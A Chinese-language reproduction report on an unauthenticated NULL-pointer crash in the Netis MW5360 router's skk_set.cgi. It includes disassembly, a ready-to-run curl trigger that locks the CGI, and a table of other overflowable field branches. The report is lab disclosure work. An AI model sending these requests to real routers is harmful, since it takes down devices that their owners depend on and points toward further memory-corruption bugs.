# VULN-mw5360-46-nullderef-settbl-ipv6 —— Netis MW5360 V1.0.1.7563 skk_set.cgi time_set/ipv6LanIpAddr type10 分支 strchr 未判空 NULL 解引用（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，boa 对 `/cgi-bin/*.cgi` 一律 exec 它）→
  `/cgi-bin/skk_set.cgi` → `skk_set` 0x419790 → `loop_set` 0x4193b4 →
  `CGI_SET_FUNC_MAP`（0x43b2a0，20 字节表项）的 `time_set` 表项（0x43b6c4）
  → `setTblList` 0x41653c → `loop_setTbl` 0x41552c 的 **type 10（IPv6）分支 0x416074**
- 类型：**未认证 NULL 指针解引用 → SIGSEGV（CWE-476 / DoS）**——
  `loop_setTbl` 的 type 10 分支对 form 值调用 `strchr(value,'/')` 之后**不判空**就
  往返回值处写 NUL：

  ```
  00416074  lw    a0, 0x34($fp)      ; form 值
  00416078  addiu a1, $zero, 0x2f    ; '/'
  0041607c  jal   strchr             ; PLT 0x42a4c0
  00416084  sw    v0, 0x3c($fp)
  00416088  lw    t8, 0x3c($fp)
  0041608c  sb    zero, ($t8)        ; <-- 无判空：value 里没有 '/' 时 t8 == 0
  ```

  form 值里没有 `/` 时 `strchr` 返回 NULL，`sb zero, (0)` 往地址 0 写 1 字节 →
  SIGSEGV。二进制自带 segv_handler（0x407190）在 `/var/log/boa.log` 记
  `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`，CGI 死在请求中途（HTTP 200 空 body），
  并留下全局锁文件 `/var/tmp/lock_all.lock`，之后所有 `skk_set.cgi` 请求返回 `["LOCK"]`。
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`，表单
  `mode_name=skk_set&time_set=1&app=sys_time&wl_link=0&ntpEnabled=1&
  ipv6LanIpAddr=2001:db8::1&CountryStr=RU`
  （`ipv6LanIpAddr` 是 type 10 字段，value 故意**不带** `/`）
- 与同固件其他条目的区别：
  - **不是 VULN-mw5360-41**（`time_set/ntpTimeZone`，type 16 Base64 分支 0x416020：
    `Base64decode` 写穿 0x100 栈缓冲），**不是 VULN-mw5360-42**
    （`time_set/ntpServIp`，type 2 strcpy 分支 0x415ee0 的 MIB 越界写），
    **不是 VULN-mw5360-23**（`urlFilterList/comment`，同一 type 16 分支的 MIB 越界）。
  - **不是 CVE-2026-152159**（`loop_setTbl` 的 IP 地址分支 0x415f8c，type 6，把 form 值
    `strcpy` 进 0x100 栈缓冲）。
  - **不是 CVE-2026-76071**（`ipFilterList=mod destHost`，type 12 分支 0x4161e8 的
    `sscanf "%d,%[^,],%[^,]"` 写穿两个 16 字节栈缓冲）。
  - **不是 VULN-mw5360-38**（`ipv6FilterList/host`，type 11 分支 0x416118 的
    `sscanf "%d,%s"` 写穿 0x100 栈缓冲）。
  - **不是 VULN-mw5360-39 / 40**（那两条是 `login_app.cgi` 缺 password、
    `skk_survey.cgi` 缺 wlan_idx_num 各自的空指针解引用，函数与入口都不同）。
  - 本条崩在 **type 10（IPv6）分支内 0x41608c 的 `sb zero, (t8)`**，与以上分支都不同。
- 可观察现象（对照 → 触发）：
  - 基线：`/var/log/boa.log` 无 segv_handler 行；`skk_get.cgi?...routerState` 返回
    `"login_flag":"0"`（未登录）
  - 对照 1：`ipv6LanIpAddr=2001:db8::1/64`（带 `/`）→ HTTP 200 `["SUCCESS"]`，
    随后 `skk_get.cgi` 读回 `ipv6LanIpAddr` = `2001:db8::1/64`，boa.log 无 segv 行
  - 对照 2：`ipv6LanIpAddr=fd00::1/48`（带 `/`，第二个合法值）→ `["SUCCESS"]`，
    读回 `fd00::1/48`，无 segv 行
  - 对照 3：`time_set` 的 POST 完全不带 ipv6 字段（只发 `ntpServIp=1.1.1.1`）→
    `["SUCCESS"]`，`ipv6LanIpAddr` 保持 `fd00::1/48`，无 segv 行
  - 触发：`ipv6LanIpAddr=2001:db8::1`（无 `/`）→ HTTP 200、**body 为空**（CGI 在打印
    状态字之前就崩死），boa.log 新增
    `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（segv 计数 0 → 1）
  - 崩后：下一条 `skk_set.cgi` 请求 → `["LOCK"]`
  - 仍活：`GET /login.html` → 200（boa 本身没死，只死 CGI 子进程）
- 证据（本目录）：
  - `evidence/VULN-mw5360-46-nullderef-settbl-ipv6.pcap` —— **164 帧**真实抓包，
    93684 字节，sha256
    `69e12b5b6a7ac5b9678ccf767827f2db363810314cf460ab47f44e5785e5e112`
  - `poc/vuln-mw5360-46-nullderef-settbl-ipv6.py` —— 可独立运行的 PoC，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告
  - 本次运行 nonce：`RV-2fb84e10316cac74652bfb33`（PCAP 原始字节里出现 **8** 次 =
    pcap 内 8 个 HTTP 请求的 `X-Repro-Nonce` 头）

CVSS 3.1（按实测：未认证可触发、单请求稳定崩掉 CGI 子进程并锁死 skk_set.cgi）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**

## 2. 前置条件与边界

- 不需要任何 Cookie：`/cgi-bin/skk_set.cgi` 在出厂默认 MIB 态被 `IGD_GetCgiHandler`
  0x407900 的旁路放行（flags=1 表项；`skk_get.cgi` 返回 `"login_flag":"0"`，PoC 请求
  前先确认）。
- 必须在**全新容器（出厂默认态）**上跑：一次崩溃会留下全局锁文件，之后所有 `skk_set`
  返回 `["LOCK"]`；本 PoC 把 3 个对照放在触发之前一次跑完。
- 触发所需字段：`mode_name=skk_set&time_set=1&app=sys_time&wl_link=0&ntpEnabled=1&
  ipv6LanIpAddr=2001:db8::1&CountryStr=RU`（`time_set` 是 `CGI_SET_FUNC_MAP` 的键名，
  `ipv6LanIpAddr` 是 mib 表里 type 10 的字段名，两者都出现在同一个 form 里，即进
  `setTblList` → `loop_setTbl` 的路径）。`app=sys_time`、`CountryStr=RU` 沿用
  `var/web/js/time_setting_new.js` 的 `time_set` 请求字段形态，非触发必需。
- 判定不靠 HTTP 状态码：对照与触发都是 HTTP 200；区别是 **body 是否为空**、
  boa.log 是否新增 segv_handler 行、崩后 `["LOCK"]`。
- 边界：本 PoC 只用 `ipv6LanIpAddr` 一个 type 10 字段；同分支的 `ipv6Dns1`（type 10，
  MIB 0xa8b8）、`ipv6Dns2`（type 10，MIB 0xa8d9）以及 ipv6StaticRouteList 子表的
  `dstAddr`/`nexthop`（type 10）同属 0x416074 分支，走同一崩溃点，未逐个单独出 PoC。
- 只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证，未测真实设备。

## 3. 复现环境

- 镜像：tag `:1.0.1.7563`（`docker images` 自发现），digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 `MW5360_V1.0.1.7563.bin` sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （rootfs 原样入镜像，未改动）；`/bin/netis.cgi` MIPS32-LE/uClibc，
  qemu-mipsel-static 11.1.2
- 容器：`docker run -itdP --name mw5360_sweep2_3 <镜像>`（只发布 80/tcp；
  本轮 `0.0.0.0:56593->80/tcp`，由 `docker port` 现查）
- 观测：`docker exec mw5360_sweep2_3 /hostbin/busybox sh -c 'cat /var/log/boa.log'`
  （镜像只发布 80/tcp；PoC 用 `docker ps` 按端口反查容器名）
- 抓包：宿主机 `lo0`，filter `tcp port 56593`；PoC 走 127.0.0.1 且禁用 HTTP 代理

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_sweep2_3 "$IMG"
PORT=$(docker port mw5360_sweep2_3 80/tcp | sed 's/.*://')
# 等 GET /login.html 返回 200

# 2) 一体化抓包 + 严格验证（本次 pcap 就是这样抓到的）
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-46-nullderef-settbl-ipv6.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-46-nullderef-settbl-ipv6 \
    --iface lo0 --capture-port $PORT --max-secs 60 --json

# 3) 回写 MANIFEST（换新容器，沿用已抓到 PCAP 的 nonce）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-46-nullderef-settbl-ipv6.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-46-nullderef-settbl-ipv6 \
    --nonce RV-2fb84e10316cac74652bfb33 --update-manifest
```

手工最小复现（curl）：

```bash
# 对照（带 /，应 ["SUCCESS"]）
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&time_set=1&app=sys_time&wl_link=0&ntpEnabled=1&ipv6LanIpAddr=2001:db8::1/64&CountryStr=RU"
# 触发（不带 /，HTTP 200 空 body）
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&time_set=1&app=sys_time&wl_link=0&ntpEnabled=1&ipv6LanIpAddr=2001:db8::1&CountryStr=RU"
docker exec mw5360_sweep2_3 /hostbin/busybox sh -c 'tail -2 /var/log/boa.log'
#   -> ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-46-nullderef-settbl-ipv6.pcap`；帧数 **164**；93684 字节；
  sha256 `69e12b5b6a7ac5b9678ccf767827f2db363810314cf460ab47f44e5785e5e112`
- nonce：`RV-2fb84e10316cac74652bfb33`（`MANIFEST.json` 的 `nonce`；PCAP 原始字节出现
  **8** 次 = pcap 内 8 个 HTTP 请求的 `X-Repro-Nonce` 头，证明抓包来自这次运行）
- 抓包元数据：`evidence/MAP.tsv`（file / sha256 / 164 / lo0 / `tcp port 56593`）
- 逐流摘要（`tshark -r ... -d tcp.port==56593,http -Y http`）：

| frame | 流 | 内容 |
|---|---|---|
| 5 / 23 | 0 | `GET /cgi-bin/skk_get.cgi?...routerState` → 200（未登录 `login_flag=0`） |
| 32 / 37 | 1 | `POST /cgi-bin/skk_set.cgi`（对照 1，`ipv6LanIpAddr=2001:db8::1/64`）→ 200 `["SUCCESS"]` |
| 45 / 63 | 2 | `GET ...routerState` → 200（读回 `2001:db8::1/64`） |
| 72 / 77 | 3 | `POST /cgi-bin/skk_set.cgi`（对照 2，`ipv6LanIpAddr=fd00::1/48`）→ 200 `["SUCCESS"]` |
| 85 / 105 | 4 | `GET ...routerState` → 200（读回 `fd00::1/48`） |
| 114 / 119 | 5 | `POST /cgi-bin/skk_set.cgi`（对照 3，只发 `ntpServIp=1.1.1.1`，无 ipv6 字段）→ 200 `["SUCCESS"]` |
| 127 / 147 | 6 | `GET ...routerState` → 200（`ipv6LanIpAddr` 仍 `fd00::1/48`） |
| 156 / 160 | 7 | `POST /cgi-bin/skk_set.cgi`（**触发**，`ipv6LanIpAddr=2001:db8::1`，无 `/`）→ 200，body **为空** |

- 抓包窗口在 frame 164（对 frame 160 响应的 ACK）处结束：PoC 随后发的
  "崩后 skk_set → `["LOCK"]`" 与 `GET /login.html` 两条请求没进 pcap，它们在 PoC 的
  运行输出里被验证过（§5.2）。验证器判 PASS 所需的 nonce 绑定（8 次）与触发请求
  （frame 156）都在 pcap 内。
- 触发请求的 body（frame 156 的 `http.file_data` 解码后，逐字节核对）：
  `mode_name=skk_set&time_set=1&app=sys_time&wl_link=0&ntpEnabled=1&CountryStr=RU&ipv6LanIpAddr=2001%3Adb8%3A%3A1`
  —— 即 `ipv6LanIpAddr=2001:db8::1`，**不含 `/`**。

### 5.2 关键响应 / 日志

PoC 在验证运行中的输出（`repro-verify.sh --capture-port` 的运行，同一 PoC、同一 nonce）：

```
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] control: ipv6LanIpAddr='2001:db8::1/64' (has '/') -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: ipv6LanIpAddr reads back as the value just set and no segv_handler line: HTTP 200 ipv6LanIpAddr='2001:db8::1/64'
[PASS] control: IPv6 value with '/' adds no segv_handler to boa.log: segv_count 0->0
[PASS] control: a second IPv6 value with '/' ('fd00::1/48') also succeeds and reads back: HTTP 200 readback='fd00::1/48'
[PASS] control: second valid IPv6 value adds no segv_handler to boa.log: segv_count 0->0
[PASS] control: time_set POST without any ipv6 field -> ["SUCCESS"] and ipv6LanIpAddr unchanged: HTTP 200 ipv6LanIpAddr='fd00::1/48'
[PASS] control: request without ipv6 field adds no segv_handler to boa.log: segv_count 0->0
[PASS] trigger: ipv6LanIpAddr='2001:db8::1' (no '/') does not return ["SUCCESS"] (CGI dies mid-request): HTTP 200 body=''
[PASS] trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV): segv_count 0->1 tail= | ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] post-crash: next skk_set.cgi request returns ["LOCK"]: HTTP 200 body='["LOCK"]'
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS ...
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为
`./skk_set.cgi(segv_handler+0x40)[0x4071d0]`，`/var/tmp/lock_all.lock` 被留下；
boa 仍在服务 `/login.html`（200）。

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000）

- `skk_set` 0x419790 → `loop_set` 0x4193b4 遍历 `CGI_SET_FUNC_MAP` 0x43b2a0（20 字节表项）；
  `time_set` 表项在 0x43b6c4：name "time_set"、f1 0x4148f4 `time_set`、f2 0x41493c
  `time_call`、f3 0x4409d0 `ex_timeset`；`loop_set` 在 0x419594 `jal setTblList`。
- `setTblList` 0x41653c：`get_form_value(params,"wl_idx")`（0x416560）为空 → 跳过 wlan 表；
  0x4165f0..0x416618 调用 `loop_setTbl(params, entry, 0x43d5d8 /* mib_table */,
  *(u32*)0x43b8e0 /* pMib */)`。
- `loop_setTbl` 0x41552c：`sltiu t8,type,0x12`（0x4155d8）→ 跳表 0x427ac8；
  **下标 10 → 0x416074**（type 10 分支）。
- type 10 分支（0x416074..0x416114，无任何判空）：

```
00416074  lw    a0, 0x34($fp)        ; form 值
00416078  addiu a1, $zero, 0x2f      ; '/'
0041607c  jal   strchr               ; PLT 0x42a4c0
00416084  sw    v0, 0x3c($fp)
00416088  lw    t8, 0x3c($fp)
0041608c  sb    zero, ($t8)          ; <-- strchr 返回 NULL 时写地址 0
00416090  lw    t8, 0x3c($fp)
00416094  addiu t8, t8, 1
00416098  move  a0, t8
0041609c  jal   atoi                 ; 前缀长度 -> sb 0x198($fp)
004160b0..004160c4  inet_pton(AF_INET6=10, value, $fp+0x199)
004160f8..00416108  memcpy(pMib+offset, $fp+0x198, 0x21)
```

- `ipv6LanIpAddr` 的 MIB 描述符（`libapmib.so` 的 0x44 字节描述符表，记录在文件偏移
  0x3c7e4，名称内联在 +4）：**type = 10、offset = 0xa890、size = 33、stride = 33**。
  同表另两个 type 10 字段：`ipv6Dns1`（记录 @0x3c97c，offset 0xa8b8，size 33）、
  `ipv6Dns2`（记录 @0x3c9c0，offset 0xa8d9，size 33）。
- 描述符表布局（实测与 41/42 一致）：name@+4（40 字节）、type@+0x2c、offset@+0x30、
  size@+0x38（u16）、stride@+0x3a（u16）、sub@+0x3c；记录首字（oid）为 0 作表尾。

### 5.4 全表扫描（本轮对 libapmib 描述符表的系统排查，供后续接手）

`libapmib.so` 的 0x44 字节描述符表按 run 拆分（文件偏移 / 记录数 / 用途）：

| 表 | 文件偏移 | 记录数 | 主要类型 |
|---|---|---|---|
| 主 MIB 表（`mib_table`） | 0x39bcc..0x3cf54 | 194（表尾零记录 @0x3cf54） | type0×96, type1×32, type2×14, type16×11, type6×10, type17×8, type7×7, type10×3, 复合 18..32×12 |
| WLAN 表（`mib_wlan_table`） | 0x37f1c..0x39b88 | 107 | type0×80, type1×6, type7×6, type2×6, type16×4, 19/26/28/29 各 1 |
| ipFilterList 行子表 | 0x368cc | 8 | comment(16,32)、srcHost(12,9)、destHost(12,9)、port(13)、day(1)、time(14) → CVE-2026-76071 用 destHost |
| ipv6FilterList 行子表 | 0x366ac | 7 | comment(16,32)、host(11,34)、port(13)、time(14) → VULN-38 用 host |
| portFwList 行子表 | 0x36b30 | 5 | comment(16,32)、ipAddr(6,4)、extPort/intPort(13) → VULN-06/22 |
| urlFilterList 行子表 | 0x3637c | 5 | comment(16,32)、url(16,128)、day(1)、time(14) → VULN-23 |
| macFilterList 行子表 | 0x36514 | 5 | comment(16,32)、macAddr(4)、day(1)、time(14) |
| ipv6StaticRoute 行子表 | 0x36090 | 4 | comment(16,32)、dstAddr(10,33)、nexthop(10,33)、metric(0) |
| staticRoute 行子表 | 0x361e4 | 5 | comment(16,32)、type、dstAddr/netmask/gateway(6) |
| apnConfigList 行子表 | 0x35e70 | 7 | 5 个 type16(32) + apnAuth(0) + apnidx(1) |
| qosList 行子表 | 0x35c94 | 6 | comment(16,32)、macAddr(4)、rate/ceil(1) |
| 其余 MAC/注释行子表 | 0x359ec / 0x35afc / 0x35bc8 / 0x36cc8 / 0x37b20 | 2..4 | comment(16,32)、macAddr(4)、time(14) 等 |
| 设备信息块 | 0x37c30 | 8 | SN(2,24)、PUID(2,24)、NIC*_ADDR(4) 等 |

`loop_setTbl` 类型跳表 0x427ac8（type 0..17 → 分支）：

| type | 分支地址 | 行为 | 已有条目 / 本轮判定 |
|---|---|---|---|
| 0 | 0x415e58 | atoi→1 字节 | - |
| 1 | 0x415e9c | atoi→2 字节 | - |
| 2 | 0x415ee0 | `strcpy(pMib+off, value)` 无界 | VULN-42（ntpServIp）；其余 type2 字段（deviceName 65、modelName 32、venderName 32、domainName 32、usb3gPassword 32、usb3gPinCode 8、usb3gApn 24、usb3gDialNum 16、usb3gPDPType 32、usb3gplmn 16、usb3gBandStr 4096/stride4、pingWdogIp 128、backupImei 32；wlan 表：wdsWepKey 27、wdsPsk 64、meshID 33、meshWpaPSK 64、wscPin 9、CountryStr 4）同分支同根因，未单独建条 |
| 3,5,8,9 | 0x4164e4 | no-op | - |
| 4 | 0x415f1c | str2mac → 6 字节 | wlanMacAddr、macAddr 等；str2mac 固定写 6 字节，未见越界 |
| 6 | 0x415f58 | `strcpy` 到 0x100 栈缓冲 + inet_aton | CVE-2026-152159（lanIpAddr）；其余 type6 字段（lanSubMask/lanDefGw/dhcpClientStart/dhcpClientEnd/dns1/dns2/dmzHost/lanDns1/lanDns2，及子表 dstAddr/netmask/gateway/ipAddr）同分支同根因，未单独建条 |
| 7 | 0x415fe0 | atoi→4 字节 | - |
| 10 | **0x416074** | `strchr(value,'/')` 不判空 → `sb zero,(NULL)` | **本条 VULN-46**（ipv6LanIpAddr）；同分支 ipv6Dns1/ipv6Dns2/ipv6StaticRoute dstAddr·nexthop |
| 11 | 0x416118 | `sscanf "%d,%s"` → 0x174 + 0x100 栈缓冲（%s 无宽度） | VULN-38（ipv6FilterList host）；同分支也只能在子表（host 唯一） |
| 12 | 0x4161e8 | `sscanf "%d,%[^,],%[^,]"` → 两个 16 字节栈缓冲（无宽度） | CVE-2026-76071（ipFilterList destHost）；srcHost 同分支同根因 |
| 13 | 0x4162c4 | `sscanf "%d-%d"` → 4 字节 | port/extPort/intPort，无栈越界 |
| 14 | 0x416338 | `"all"` 或 `sscanf "%d:%d-%d:%d"` → 4 字节 | time 字段，无栈越界 |
| 15 | 0x416434 | setIfindex | - |
| 16 | 0x416020 | `Base64decode($fp+0x40)` 无界 + `strcpy(pMib+off)` | VULN-41（ntpTimeZone）+ VULN-23（urlFilterList comment）；其余 type16（username 32、password 64、usb3gUsername 32、ddnsDomainName 128、ddnsUsername 32、ddnsPassword 32、smbUsername/ftpUsername 32、smbPassword/ftpPassword 32；wlan 表 ssid 33、wepKey 27、defaultSSID 33、wpaPsk 64；各 list 子表 comment 32、url 128、apn* 32）同分支同根因 |
| 17 | 0x41647c | `sscanf "%d,%d"` → 写 4+1 字节到 MIB | remoteFTP/DLNA/SAMBA/HTTP/HTTPS/PING/SSH/Telnet（size 5），无栈越界 |

结论：本轮全表过完后，**唯一未覆盖且能独立复现的分支是 type 10 的 strchr 未判空**
（0x41608c），其余 type 2/6/11/12/16 的越界点都已被 41/42/23/152159/76071/38 等条目以
「同分支同根因」覆盖（只差字段），未重复建条。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 1 | `ipv6LanIpAddr=2001:db8::1/64` | 200 `["SUCCESS"]`、读回、无崩溃 | 200 `["SUCCESS"]`、读回一致、segv_count 仍 0 |
| 对照 2 | `ipv6LanIpAddr=fd00::1/48` | 200 `["SUCCESS"]`、读回、无崩溃 | 200 `["SUCCESS"]`、读回一致、segv_count 仍 0 |
| 对照 3 | 只发 `ntpServIp=1.1.1.1`（无 ipv6 字段） | 200 `["SUCCESS"]`、`ipv6LanIpAddr` 不变、无崩溃 | 200 `["SUCCESS"]`、仍 `fd00::1/48`、segv_count 仍 0 |
| 触发 | `ipv6LanIpAddr=2001:db8::1`（无 `/`） | CGI 崩掉：空 body | 200、空 body |
| 触发证据 | 读 `/var/log/boa.log` | 出现 skk_set 的 segv_handler 行 | `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（0→1） |
| 崩溃后状态 | 再发一次普通 skk_set | `["LOCK"]`（锁文件残留） | `["LOCK"]` |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「对照不崩 + 触发稳定 SIGSEGV（日志有 segv_handler 行）+ 崩后状态翻转 +
触发请求体里的字段确实不带 `/`」→ PASS（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **未验证控制流/代码执行**：崩点是往地址 0 写 1 字节（NULL 页），无可控写入地址，
  故 CVSS 只按 A:H 计 7.5，不声称 RCE。
- **未逐个测试同分支其它 type 10 字段**：`ipv6Dns1`、`ipv6Dns2`（主表）与
  ipv6StaticRoute 子表的 `dstAddr`/`nexthop` 同走 0x416074 分支，理论上同样崩；
  未单独出 PoC。
- **未测「子表 type 10 字段」的入口**：ipv6StaticRoute 的东西要经 `ipv6StaticRouteList`
  的 `add/mod` 路径进入，未验证该入口能否被未认证请求触到（本条用主表的
  `ipv6LanIpAddr`，最简）。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求。
- **抓包窗口截尾**：pcap 在触发请求的响应（frame 160）后的 ACK（frame 164）处结束，
  「崩后 LOCK」与「login.html 200」两条请求未进 pcap（PoC 输出里有验证结果）。
- **未做跨设备的风险评估**：只按本固件二进制实测；同厂其它固件是否同表未查。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编与
  `ADDRS/DISL/SYMS/STUBS`）与 `netis.cgi.dis`；MIB 描述符表取自
  `rootfs/lib/libapmib.so`（0x44 字节记录）。
- web UI：`var/web/js/time_setting_new.js`（`time_set` 请求的字段集）。
- 同固件其他交付：`REPORT-VULN-mw5360-41-stkof-settbl-ntptimezone.md`（type 16 分支）、
  `REPORT-VULN-mw5360-42-oobw-settbl-ntpservip.md`（type 2 分支）、
  `REPORT-CVE-2026-152159.md`（type 6 分支）、`REPORT-CVE-2026-76071.md`（type 12 分支）、
  `REPORT-VULN-mw5360-38-stkof-ipv6filterlist-host.md`（type 11 分支）、
  `REPORT-VULN-mw5360-23-oobw-urlfilter-comment.md`（type 16 的 MIB 越界）、
  `REPORT-VULN-mw5360-39-nullderef-loginapp.md` / `REPORT-VULN-mw5360-40-nullderef-skksurvey.md`
  （另外两条空指针解引用）。
